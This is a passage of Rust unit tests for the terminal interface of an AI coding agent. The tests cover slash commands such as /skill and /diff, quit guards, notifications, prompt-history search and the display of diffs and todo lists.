        tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    }
    let sent = sent.expect("the brief reaches the model");
    assert!(
        sent.contains("AGENTS.md") && sent.contains("write_file"),
        "{sent}"
    );
    assert_ne!(sent, "/init");

    let mut busy = App::new();
    busy.is_streaming = true;
    let cells = busy.history.len();
    busy.insert_str_at_cursor("/init");
    busy.submit();
    assert_eq!(
        busy.history.len(),
        cells,
        "nothing is sent while a turn runs"
    );
    assert!(busy.steering_queue.is_empty(), "and nothing is queued");
    assert!(busy.status.contains("/init"), "{}", busy.status);
}

fn skills_fixture(skills: &[(&str, &str, &str)]) -> Arc<deep_code_agent::SkillRegistry> {
    let dir = tempfile::tempdir().unwrap();
    for (name, description, body) in skills {
        let skill = dir.path().join(name);
        std::fs::create_dir_all(&skill).unwrap();
        std::fs::write(
            skill.join("SKILL.md"),
            format!("---\nname: {name}\ndescription: {description}\n---\n{body}\n"),
        )
        .unwrap();
    }
    let registry = deep_code_agent::SkillRegistry::discover(dir.path());
    // The registry holds its own copies; the directory may go.
    assert_eq!(registry.len(), skills.len());
    Arc::new(registry)
}

/// `/skill` alone lists what was discovered; an unknown name is refused in
/// the status line without sending anything.
#[test]
fn skill_lists_and_refuses_unknown_names() {
    let mut app = App::new();
    app.skills = skills_fixture(&[
        ("release", "ship a version", "run the workflow"),
        ("review", "check a diff", "read it"),
    ]);
    assert!(app.handle_slash_command("/skill"));
    assert!(
        matches!(
            app.history.last(),
            Some(HistoryCell::System { text })
                if text.contains("release — ship a version") && text.contains("review — check a diff")
        ),
        "{:?}",
        app.history.last()
    );

    let cells = app.history.len();
    assert!(app.handle_slash_command("/skill nope now"));
    assert_eq!(app.history.len(), cells, "an unknown skill sends nothing");
    assert!(app.status.contains("nope"), "{}", app.status);

    let mut bare = App::new();
    bare.skills = Arc::new(deep_code_agent::SkillRegistry::default());
    assert!(bare.handle_slash_command("/skill"));
    assert!(
        matches!(bare.history.last(), Some(HistoryCell::System { text }) if text.contains("SKILL.md")),
        "{:?}",
        bare.history.last()
    );
}

/// `/skill <name> <args>` sends the body as the turn, with `$ARGUMENTS`
/// substituted — or the arguments appended when the body has no placeholder
/// — while the transcript shows the command line. Refused mid-stream.
#[tokio::test]
async fn skill_sends_the_body_with_arguments_and_refuses_mid_stream() {
    let captured = std::sync::Arc::new(std::sync::Mutex::new(None));
    let make = |captured: &Arc<std::sync::Mutex<Option<String>>>| {
        let mut app = App::new();
        app.runtime = Arc::new(deep_code_agent::AgentRuntime::new(
            BriefCapturingClient {
                last_user_message: Arc::clone(captured),
            },
            deep_code_agent::ToolRegistry::new(),
        ));
        app.skills = skills_fixture(&[
            (
                "fix",
                "fix an issue",
                "Fix issue $ARGUMENTS and add a test.",
            ),
            ("tidy", "tidy up", "Run the formatter."),
        ]);
        app
    };
    let wait_for = |captured: &Arc<std::sync::Mutex<Option<String>>>| {
        let captured = Arc::clone(captured);
        async move {
            for _ in 0..300 {
                if let Some(sent) = captured.lock().unwrap().take() {
                    return sent;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            panic!("the brief never reached the model");
        }
    };

    let mut app = make(&captured);
    app.insert_str_at_cursor("/skill fix #42 in the parser");
    app.submit();
    assert!(app.is_streaming);
    assert!(
        matches!(app.history.last(), Some(HistoryCell::User { text }) if text == "/skill fix #42 in the parser"),
        "{:?}",
        app.history.last()
    );
    let sent = wait_for(&captured).await;
    assert!(
        sent.contains("Fix issue #42 in the parser and add a test.")
            && !sent.contains("$ARGUMENTS"),
        "{sent}"
    );
    assert!(sent.contains("「fix」"), "{sent}");

    let mut app = make(&captured);
    app.insert_str_at_cursor("/skill tidy the src tree");
    app.submit();
    let sent = wait_for(&captured).await;
    assert!(
        sent.contains("Run the formatter.") && sent.contains("Arguments: the src tree"),
        "{sent}"
    );

    let mut app = make(&captured);
    app.insert_str_at_cursor("/skill tidy");
    app.submit();
    let sent = wait_for(&captured).await;
    assert!(sent.ends_with("Run the formatter."), "{sent}");

    let mut busy = make(&captured);
    busy.is_streaming = true;
    let cells = busy.history.len();
    busy.insert_str_at_cursor("/skill tidy");
    busy.submit();
    assert_eq!(busy.history.len(), cells);
    assert!(busy.steering_queue.is_empty());
    assert!(busy.status.contains("/skill"), "{}", busy.status);
}

/// A body longer than the turn budget goes out cut, with a note naming the
/// `skill` tool and its offset. The launch copy can be as large as its
/// `SKILL.md`, and `/skill` pasted all of it into one request.
#[tokio::test]
async fn skill_cuts_a_body_longer_than_the_turn_budget_and_names_the_tool() {
    let captured = std::sync::Arc::new(std::sync::Mutex::new(None));
    let body = format!("{}{}", "step. ".repeat(3_000), "TAIL-MARKER");
    let mut app = App::new();
    app.runtime = Arc::new(deep_code_agent::AgentRuntime::new(
        BriefCapturingClient {
            last_user_message: Arc::clone(&captured),
        },
        deep_code_agent::ToolRegistry::new(),
    ));
    app.skills = skills_fixture(&[("huge", "a long one", &body)]);
    app.insert_str_at_cursor("/skill huge");
    app.submit();

    let mut sent = None;
    for _ in 0..300 {
        if let Some(text) = captured.lock().unwrap().take() {
            sent = Some(text);
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    }
    let sent = sent.expect("the brief never reached the model");
    assert!(
        sent.contains("call the skill tool with offset"),
        "the cut has to say where the rest is: {sent}"
    );
    assert!(
        !sent.contains("TAIL-MARKER"),
        "the tail belongs to the tool, not to the turn"
    );
    assert!(
        sent.chars().count() < 13_000,
        "the turn stayed near the budget: {} chars",
        sent.chars().count()
    );
}

/// `[ui] notifications` is a config value like the model or the web
/// backend, so a runtime swap has to adopt it: turning them off and then
/// running `/clear` used to keep ringing until the process restarted.
#[test]
fn a_runtime_swap_adopts_the_notifications_setting() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    app.workspace = deep_code_agent::canonicalize(dir.path()).unwrap();
    app.global_config_path = Some(dir.path().join("config.toml"));
    assert!(app.notifications_enabled, "the builtin default is on");

    let project = dir.path().join(".deep-code");
    std::fs::create_dir_all(&project).unwrap();
    std::fs::write(project.join("config.toml"), "[ui]\nnotifications = false\n").unwrap();

    assert!(app.handle_slash_command("/clear"));
    assert!(
        !app.notifications_enabled,
        "the swap has to adopt the config, not just the fields it remembers"
    );
}

/// After `/skill ` the menu offers the skill names (with their descriptions
/// as hints) until the name is complete; accepting one fills `/skill name `.
#[test]
fn skill_names_complete_after_the_command() {
    let mut app = App::new();
    app.skills = skills_fixture(&[
        ("release", "ship a version", "x"),
        ("review", "check a diff", "x"),
        ("tidy", "tidy up", "x"),
    ]);
    app.insert_str_at_cursor("/skill re");
    let menu = app.completion.clone().expect("names are offered");
    assert_eq!(
        menu.items,
        vec![
            ("/skill release ".to_string(), "ship a version".to_string()),
            ("/skill review ".to_string(), "check a diff".to_string()),
        ]
    );
    assert!(!app.accept_completion(), "a skill still wants arguments");
    assert_eq!(app.input, "/skill release ");
    assert!(
        !app.completion_open(),
        "once the name is followed by whitespace the arguments are the user's"
    );
    app.insert_str_at_cursor("now");
    assert!(!app.completion_open());
}

fn edit_result(diff: &str, added: usize, removed: usize) -> deep_code_agent::ToolResult {
    let mut result =
        deep_code_agent::ToolResult::success("call_1", "apply_patch", r#"{"path":"a.rs"}"#);
    result.details = Some(serde_json::json!({
        "edit": {
            "path": "a.rs", "diff": diff, "added": added, "removed": removed,
            "truncated": false, "new_file": false
        }
    }));
    result
}

/// A write's result is followed by its diff block: open when it is short,
/// folded to its header past 40 lines. A result without a diff adds nothing.
#[test]
fn a_write_result_with_a_diff_gets_a_diff_cell_under_its_result() {
    let finish = |app: &mut App, result: deep_code_agent::ToolResult| {
        let turn_id = deep_code_agent::TurnId("turn_1".to_string());
        let tool_call_id = deep_code_agent::ToolCallId("call_1".to_string());
        app.apply_runtime_event(RuntimeEvent::TurnStarted {
            turn_id: turn_id.clone(),
            prompt: "edit".to_string(),
        });
        app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
            turn_id: turn_id.clone(),
            tool_call_id: tool_call_id.clone(),
            tool_name: "apply_patch".to_string(),
            arguments: serde_json::json!({ "path": "a.rs" }),
        });
        app.apply_runtime_event(RuntimeEvent::ToolCallFinished {
            turn_id: Some(turn_id),
            tool_call_id,
            result,
        });
    };

    let mut app = App::new();
    finish(&mut app, edit_result("@@ -1 +1 @@\n-old\n+new\n", 1, 1));
    let n = app.history.len();
    assert!(matches!(app.history[n - 2], HistoryCell::ToolResult { .. }));
    assert!(
        matches!(
            &app.history[n - 1],
            HistoryCell::Diff { path, diff, added: 1, removed: 1, expanded: true, .. }
                if path == "a.rs" && diff.contains("+new")
        ),
        "{:?}",
        app.history[n - 1]
    );

    let mut app = App::new();
    let long: String = (0..41).map(|i| format!("+line {i}\n")).collect();
    finish(&mut app, edit_result(&long, 41, 0));
    assert!(
        matches!(
            app.history.last(),
            Some(HistoryCell::Diff {
                expanded: false,
                ..
            })
        ),
        "{:?}",
        app.history.last()
    );

    let mut app = App::new();
    let cells = app.history.len();
    finish(
        &mut app,
        deep_code_agent::ToolResult::success("call_1", "apply_patch", "{}"),
    );
    assert!(
        !app.history[cells..]
            .iter()
            .any(|cell| matches!(cell, HistoryCell::Diff { .. }))
    );
}

/// A click on a diff header folds and unfolds that block, like a reasoning
/// header — the row is a control, so nothing is copied.
#[test]
fn a_click_on_a_diff_header_folds_and_unfolds_that_block() {
    let mut app = App::new();
    app.history.push(HistoryCell::Diff {
        path: "a.rs".to_string(),
        diff: "@@ -1 +1 @@\n-old\n+new\n".to_string(),
        added: 1,
        removed: 1,
        truncated: false,
        new_file: false,
        expanded: true,
    });
    let index = app.history.len() - 1;
    app.set_transcript_snapshot(TranscriptSnapshot {
        fold_headers: vec![(0, FoldTarget::HistoryDiff(index))],
        ..snapshot(&["▾ a.rs  +1 −1", "    @@ -1 +1 @@", "    -old", "    +new"])
    });
    app.mouse_press(1, 0);
    assert!(app.mouse_release(1, 0).is_none());
    assert!(matches!(
        &app.history[index],
        HistoryCell::Diff {
            expanded: false,
            ..
        }
    ));
    app.mouse_press(1, 0);
    app.mouse_release(1, 0);
    assert!(matches!(
        &app.history[index],
        HistoryCell::Diff { expanded: true, .. }
    ));
}

fn git_available() -> bool {
    std::process::Command::new("git")
        .arg("--version")
        .output()
        .is_ok_and(|output| output.status.success())
}

fn git(dir: &std::path::Path, args: &[&str]) {
    let output = std::process::Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
        .args(args)
        .output()
        .unwrap();
    assert!(
        output.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&output.stderr)
    );
}

/// `/diff` shows the working tree against HEAD as an open diff block and names
/// untracked files; scoped to a path it shows only that path; outside a
/// repository it says so instead of failing silently.
#[test]
fn diff_command_shows_the_working_tree_and_untracked_files() {
    if !git_available() {
        eprintln!("git not available; skipping");
        return;
    }
    let repo = tempfile::tempdir().unwrap();
    git(repo.path(), &["init", "-q"]);
    std::fs::write(repo.path().join("a.txt"), "one\ntwo\n").unwrap();
    std::fs::write(repo.path().join("b.txt"), "b\n").unwrap();
    git(repo.path(), &["add", "."]);
    git(repo.path(), &["commit", "-q", "-m", "base"]);
    std::fs::write(repo.path().join("a.txt"), "one\nthree\n").unwrap();
    std::fs::write(repo.path().join("b.txt"), "bee\n").unwrap();
    std::fs::write(repo.path().join("untracked.txt"), "?\n").unwrap();

    let mut app = App::new();
    app.workspace = deep_code_agent::canonicalize(repo.path()).unwrap();
    assert!(app.handle_slash_command("/diff"));
    let n = app.history.len();
    assert!(
        matches!(
            &app.history[n - 2],
            HistoryCell::Diff { diff, added: 2, removed: 2, expanded: true, .. }
                if diff.contains("-two") && diff.contains("+three") && diff.contains("+bee")
        ),
        "{:?}",
        app.history[n - 2]
    );
    assert!(
        matches!(&app.history[n - 1], HistoryCell::System { text } if text.contains("untracked.txt")),
        "{:?}",
        app.history[n - 1]
    );

    assert!(app.handle_slash_command("/diff a.txt"));
    assert!(
        matches!(
            app.history.last(),
            Some(HistoryCell::Diff { path, diff, added: 1, removed: 1, .. })
                if path == "a.txt" && !diff.contains("bee")
        ),
        "{:?}",
        app.history.last()
    );

    git(repo.path(), &["add", "."]);
    git(repo.path(), &["commit", "-q", "-m", "all"]);
    assert!(app.handle_slash_command("/diff"));
    assert!(
        matches!(app.history.last(), Some(HistoryCell::System { text }) if text.contains("HEAD")),
        "{:?}",
        app.history.last()
    );

    let mut outside = App::new();
    assert!(outside.handle_slash_command("/diff"));
    assert!(
        matches!(outside.history.last(), Some(HistoryCell::System { text }) if text.contains("git")),
        "{:?}",
        outside.history.last()
    );
}

/// Esc on an idle, empty composer arms a quit and says so; the second Esc
/// quits; any other key in between disarms it. Clearing a draft with Esc does
/// NOT arm it — the press after a clear is the same reflex again, which is the
/// argument Ctrl+C's branch has always made.
#[test]
fn escape_on_an_idle_empty_composer_quits_only_on_the_second_press() {
    let mut app = App::new();
    app.handle_escape();
    assert!(
        !app.should_quit,
        "one reflexive Esc must not end the session"
    );
    assert_eq!(app.status, tr(app.lang, TextId::StatusEscQuitConfirm));
    app.clear_quit_guard();
    app.handle_escape();
    assert!(!app.should_quit, "a key in between disarms the guard");
    app.handle_escape();
    assert!(app.should_quit, "two consecutive presses quit");

    let mut app = App::new();
    app.insert_str_at_cursor("draft");
    app.handle_escape();
    assert!(app.input.is_empty() && !app.should_quit);
    assert!(
        !app.quit_armed_by(QuitKey::Esc),
        "clearing the line is not a decision to leave"
    );
    app.handle_escape();
    assert!(!app.should_quit, "the press after a clear only asks");
    app.handle_escape();
    assert!(app.should_quit, "and the one after that quits");
}

/// The two-press quit holds only while its warning is on the status row. A
/// mouse copy or a `/compact` landing replaces the warning without a key, and
/// the next press used to quit on a promise no longer on screen.
#[test]
fn the_quit_guard_lapses_when_its_warning_is_replaced() {
    for key in [QuitKey::Esc, QuitKey::CtrlC] {
        let mut app = App::new();
        let press = |app: &mut App| match key {
            QuitKey::Esc => app.handle_escape(),
            QuitKey::CtrlC => app.handle_ctrl_c(),
        };
        press(&mut app);
        assert!(app.quit_armed_by(key), "{key:?}");
        app.finish_compaction(deep_code_agent::CompactNowOutcome::NothingToFold);
        press(&mut app);
        assert!(!app.should_quit, "{key:?}: its warning was gone");
        assert!(app.quit_armed_by(key), "{key:?}: asked again instead");
        press(&mut app);
        assert!(app.should_quit, "{key:?}");
    }
}

/// A turn that ran for a while rings the terminal when it ends, an approval
/// always does, a quick turn never does, and `[ui] notifications = false`
/// silences all of it. The pending notification is taken exactly once.
#[test]
fn long_turns_and_approvals_notify_but_quick_turns_do_not() {
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    let finished = |app: &mut App, age: std::time::Duration| {
        app.is_streaming = true;
        app.streaming_since = std::time::Instant::now().checked_sub(age);
        app.apply_runtime_event(RuntimeEvent::TurnFinished {
            turn_id: turn_id.clone(),
            usage: None,
            telemetry: None,
        });
    };
    let mut app = App::new();
    finished(&mut app, std::time::Duration::from_secs(1));
    assert_eq!(app.take_notification(), None, "a quick turn stays silent");

    finished(
        &mut app,
        NOTIFY_MIN_TURN + std::time::Duration::from_secs(1),
    );
    assert_eq!(app.take_notification(), Some(Notification::TurnFinished));
    assert_eq!(app.take_notification(), None, "taken once");

    let request = deep_code_agent::ApprovalRequest {
        approval_id: deep_code_agent::ApprovalId::new(),
        authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
        network: false,
        call_id: "call_1".to_string(),
        tool_name: "mock_echo".to_string(),
        description: "echo".to_string(),
        arguments: serde_json::json!({}),
        risk_level: deep_code_agent::RiskLevel::Low,
        requires_sandbox: false,
        read_only: true,
        matched_rule: None,
        justification: None,
        resolved_target: None,
        preview: None,
        safety_notes: Vec::new(),
    };
    app.is_streaming = true;
    app.apply_runtime_event(RuntimeEvent::ApprovalRequired {
        turn_id: Some(turn_id.clone()),
        tool_call_id: None,
        request: request.clone(),
    });
    assert_eq!(app.take_notification(), Some(Notification::ApprovalNeeded));

    let mut silent = App::new();
    silent.notifications_enabled = false;
    finished(&mut silent, NOTIFY_MIN_TURN * 2);
    silent.pending_approval = None;
    silent.is_streaming = true;
    silent.apply_runtime_event(RuntimeEvent::ApprovalRequired {
        turn_id: Some(turn_id),
        tool_call_id: None,
        request,
    });
    assert_eq!(silent.take_notification(), None);

    assert!(
        Notification::TurnFinished
            .terminal_sequence()
            .starts_with('\x07')
    );
    assert!(
        Notification::ApprovalNeeded
            .terminal_sequence()
            .contains("\x1b]9;deep-code")
    );
}

/// Sent prompts are appended to the workspace's history file — text only,
/// never a `/apikey` line, never the same prompt twice in a row — and the
/// file reads back oldest first.
#[test]
fn remembered_prompts_persist_to_the_history_file() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("history").join("h.jsonl");
    let mut app = App::new();
    app.prompt_history_path = Some(path.clone());
    app.remember_prompt("first");
    app.remember_prompt("/apikey sk-secret");
    app.remember_prompt("second");
    app.remember_prompt("second");
    assert_eq!(
        crate::prompt_history::load(&path, PROMPT_HISTORY_CAP)
            .into_iter()
            .map(|entry| entry.text)
            .collect::<Vec<_>>(),
        vec!["first", "second"]
    );
}

/// Ctrl+R shows the newest prompt containing the query, steps to older ones,
/// restarts from the newest when the query changes, keeps the last match when
/// nothing older matches, and Esc puts the draft back while Enter keeps the
/// recalled prompt.
#[test]
fn ctrl_r_searches_the_history_backwards_and_restores_the_draft_on_escape() {
    let mut app = App::new();
    for text in ["fix the parser", "run tests", "fix the lexer"] {
        app.prompt_history.push(HistoryPrompt {
            text: text.to_string(),
            ..Default::default()
        });
    }
    app.insert_str_at_cursor("my draft");

    app.history_search_start();
    assert!(app.history_search_open());
    assert_eq!(
        app.input, "fix the lexer",
        "an empty query shows the newest prompt"
    );
    for ch in "FIX".chars() {
        app.history_search_push(ch);
    }
    assert_eq!(app.input, "fix the lexer", "matching ignores case");
    assert!(
        search_status(&app).contains("1 / 2"),
        "{}",
        search_status(&app)
    );
    app.history_search_older();
    assert_eq!(app.input, "fix the parser");
    assert!(
        search_status(&app).contains("2 / 2"),
        "{}",
        search_status(&app)
    );
    app.history_search_older();
    assert_eq!(
        app.input, "fix the parser",
        "nothing older: the last match stays"
    );
    assert!(
        search_status(&app).contains("无匹配"),
        "{}",
        search_status(&app)
    );
    app.history_search_push('z');
    assert!(
        search_status(&app).contains("无匹配"),
        "{}",
        search_status(&app)
    );
    app.history_search_backspace();
    assert_eq!(
        app.input, "fix the lexer",
        "a changed query restarts from the newest"
    );
    app.history_search_cancel();
    assert!(!app.history_search_open());
    assert_eq!(app.input, "my draft", "Esc puts the draft back");
    assert!(app.status.is_empty());

    app.history_search_start();
    app.history_search_push('r');
    app.history_search_accept();
    assert!(!app.history_search_open());
    assert_eq!(
        app.input, "fix the lexer",
        "Enter keeps the recalled prompt"
    );

    let mut empty = App::new();
    empty.history_search_start();
    assert!(
        search_status(&empty).contains("还没有历史"),
        "{}",
        search_status(&empty)
    );
    empty.history_search_cancel();
}

/// Accepting a search that never matched — an empty history, the first Ctrl+R
/// in a workspace — puts the draft back, pictures and all. The search took the
/// composer, and Enter, an arrow or Ctrl+A used to leave it empty.
#[test]
fn a_search_that_never_matched_gives_the_draft_back() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    app.insert_str_at_cursor("my long draft that took a while to type ");
    assert!(app.attach_image(write_test_png(dir.path(), "shot.png")));
    let draft = app.input.clone();
    app.history_search_start();
    assert_eq!(app.input, "", "the search took the composer");
    app.history_search_accept();
    assert_eq!(app.input, draft);
    assert_eq!(app.attached_images.len(), 1);
}

/// A search over history keeps the draft one `↓` away, whether the search was
/// opened over it or over a prompt an `↑` walk had recalled with the draft
/// parked behind it. Opening the search used to end the walk: `↓` did nothing
/// and the next `↑` overwrote the parked draft.
#[test]
fn a_search_keeps_the_draft_one_down_arrow_away() {
    let fill = |app: &mut App| {
        for text in ["alpha", "beta", "gamma"] {
            app.prompt_history.push(HistoryPrompt {
                text: text.to_string(),
                ..Default::default()
            });
        }
    };

    // Opened over the draft, a match accepted: ↓ walks newer, then back.
    let mut app = App::new();
    fill(&mut app);
    app.insert_str_at_cursor("my draft");
    app.history_search_start();
    app.history_search_push('b');
    app.history_search_accept();
    assert_eq!(app.input, "beta");
    app.on_down();
    assert_eq!(app.input, "gamma");
    app.on_down();
    assert_eq!(app.input, "my draft");

    // Opened during an ↑ walk, a match accepted.
    let mut app = App::new();
    fill(&mut app);
    app.insert_str_at_cursor("my draft");
    app.on_up();
    assert_eq!(app.input, "gamma");
    app.history_search_start();
    app.history_search_push('a');
    app.history_search_push('l');
    app.history_search_accept();
    assert_eq!(app.input, "alpha");
    for expected in ["beta", "gamma", "my draft"] {
        app.on_down();
        assert_eq!(app.input, expected);
    }

    // Opened during an ↑ walk, Esc: the recalled prompt, the walk where it was.
    let mut app = App::new();
    fill(&mut app);
    app.insert_str_at_cursor("my draft");
    app.on_up();
    app.on_up();
    assert_eq!(app.input, "beta");
    app.history_search_start();
    app.history_search_push('z');
    app.history_search_cancel();
    assert_eq!(app.input, "beta");
    app.on_down();
    assert_eq!(app.input, "gamma");
    app.on_down();
    assert_eq!(app.input, "my draft");

    // A query that stopped matching keeps the last match, readline style,
    // and the draft is still one ↓ past the newest.
    let mut app = App::new();
    fill(&mut app);
    app.insert_str_at_cursor("my draft");
    app.history_search_start();
    for ch in "gz".chars() {
        app.history_search_push(ch);
    }
    app.history_search_accept();
    assert_eq!(app.input, "gamma");
    app.on_down();
    assert_eq!(app.input, "my draft");
}

fn search_status(app: &App) -> String {
    app.history_search_status()
        .map_or_else(String::new, |(before, query, after)| {
            format!("{before}{query}{after}")
        })
}

/// A `todo_write` result is followed by the task list as a cell; unknown
/// statuses read as pending, and a result without a list adds nothing.
#[test]
fn a_todo_write_result_gets_a_task_list_cell() {
    let mut app = App::new();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    let tool_call_id = deep_code_agent::ToolCallId("call_1".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "plan".to_string(),
    });
    app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
        turn_id: turn_id.clone(),
        tool_call_id: tool_call_id.clone(),
        tool_name: "todo_write".to_string(),
        arguments: serde_json::json!({ "items": [] }),
    });
    let mut result = deep_code_agent::ToolResult::success(
        "call_1",
        "todo_write",
        "todo: 1/3 done, 1 in progress, 1 pending",
    );
    result.details = Some(serde_json::json!({ "todos": [
        { "content": "read", "status": "done" },
        { "content": "write", "status": "in_progress" },
        { "content": "test", "status": "someday" }
    ] }));
    app.apply_runtime_event(RuntimeEvent::ToolCallFinished {
        turn_id: Some(turn_id),
        tool_call_id,
        result,
    });
    let Some(HistoryCell::Todo { items }) = app.history.last() else {
        panic!("expected a todo cell, got {:?}", app.history.last());
    };
    assert_eq!(items.len(), 3);
    assert_eq!(items[0].state, crate::history::TodoState::Done);
    assert_eq!(items[1].state, crate::history::TodoState::InProgress);
    assert_eq!(items[2].state, crate::history::TodoState::Pending);
    assert_eq!(items[2].content, "test");
    assert!(
        HistoryCell::todo_from(Some(&serde_json::json!({ "edit": {} }))).is_none(),
        "no list, no cell"
    );
}

/// A click on a compaction title folds and unfolds the summary, like a diff
/// header — the row is a control, so nothing is copied.
#[test]
fn a_click_on_a_compaction_title_folds_and_unfolds_the_summary() {
    let mut app = App::new();
    app.history.push(HistoryCell::compaction(
        3,
        None,
        (0..20).map(|i| format!("line {i}\n")).collect(),
    ));
    let index = app.history.len() - 1;
    assert!(matches!(
        &app.history[index],
        HistoryCell::Compaction {
            expanded: false,
            ..
        }
    ));
    app.set_transcript_snapshot(TranscriptSnapshot {
        fold_headers: vec![(0, FoldTarget::HistoryCompaction(index))],
        ..snapshot(&["▸ 已折叠最早的 3 条记录"])
    });
    app.mouse_press(1, 0);
    assert!(app.mouse_release(1, 0).is_none());
    assert!(matches!(
        &app.history[index],
        HistoryCell::Compaction { expanded: true, .. }
    ));
    app.mouse_press(1, 0);
    app.mouse_release(1, 0);
    assert!(matches!(
        &app.history[index],
        HistoryCell::Compaction {
            expanded: false,
            ..
        }
    ));
}

#[test]
fn image_request_event_surfaces_omission_and_warning_is_recorded_once() {
    let mut app = App::new();
    app.lang = deep_code_agent::i18n::Lang::En;
    let before = app.history.len();
    app.apply_runtime_event(RuntimeEvent::ImageRequestPrepared {
        turn_id: deep_code_agent::TurnId("turn".into()),
        model: "text-only".into(),
        images: vec![deep_code_agent::ImageDelivery {
            observation_id: Some("fixture-observation".into()),
            message_index: 1,
            block_index: 1,
            call_id: Some("call".into()),
            image: ".deep-code/images/asset.png".into(),
            included: false,
            reason: Some("image not sent".into()),
        }],
    });
    assert!(app.status.contains("1 image(s) omitted"));
    assert_eq!(app.history.len(), before);
    app.apply_runtime_event(RuntimeEvent::Warning {
        message: "image not sent".into(),
    });
    assert_eq!(app.history.len(), before + 1);
    assert!(
        matches!(app.history.last(), Some(HistoryCell::System { text }) if text.contains("image not sent") && !text.contains("base64"))
    );
}

#[test]
fn context_listing_projects_inline_images_without_dumping_base64() {
    use deep_code_agent::{Content, ContentBlock, ImageRef, Message};
    let app = App::new();
    let messages = vec![Message::user(Content::new(vec![
        ContentBlock::Text {
            text: "inspect".into(),
        },
        ContentBlock::Image {
            image: ImageRef::Url {
                url: "data:image/png;base64,secret-pixels".into(),
                detail: None,
            },
        },
        ContentBlock::Text {
            text: "then explain".into(),
        },
    ]))];
    let text = app.context_list_lines(&messages).join("\n");
    assert!(text.contains("1 image(s)"));
    assert!(text.contains("inspect") && text.contains("then explain"));
    assert!(!text.contains("secret-pixels") && !text.contains("base64"));
}

#[tokio::test(flavor = "multi_thread")]
async fn incomplete_model_reply_keeps_text_and_explains_the_finish_without_a_retry_draft() {
    struct TruncatedClient;
    #[async_trait::async_trait]
    impl deep_code_agent::LlmClient for TruncatedClient {
        fn provider_name(&self) -> &'static str {
            "scripted"
        }
        fn model(&self) -> &str {
            "scripted"
        }
        async fn stream_chat(
            &self,
            _: deep_code_agent::ChatRequest,
        ) -> deep_code_agent::AgentResult<deep_code_agent::AgentEventStream> {
            Ok(Box::pin(async_stream::try_stream! {
                yield deep_code_agent::AgentEvent::TextDelta { text: "partial".into() };
                yield deep_code_agent::AgentEvent::finish("length");
            }))
        }
    }
    let mut app = App::new();
    app.runtime = Arc::new(AgentRuntime::new(
        TruncatedClient,
        deep_code_agent::ToolRegistry::new(),
    ));
    app.insert_str_at_cursor("test the fix");
    app.submit();
    settle_turn(&mut app).await;
    let error = app.error.as_deref().unwrap();
    assert!(error.contains("length"));
    assert!(!error.contains(app.tr(TextId::RetryHint)));
    assert!(
        app.history
            .iter()
            .any(|c| matches!(c, HistoryCell::Assistant { text } if text == "partial"))
    );
    assert!(app.runtime.unsent_messages().await.is_empty());
    app.insert_str_at_cursor("/retry");
    app.submit();
    wait_for_image_work(&mut app).await;
    assert_eq!(app.status, app.tr(TextId::RetryMissing));
}
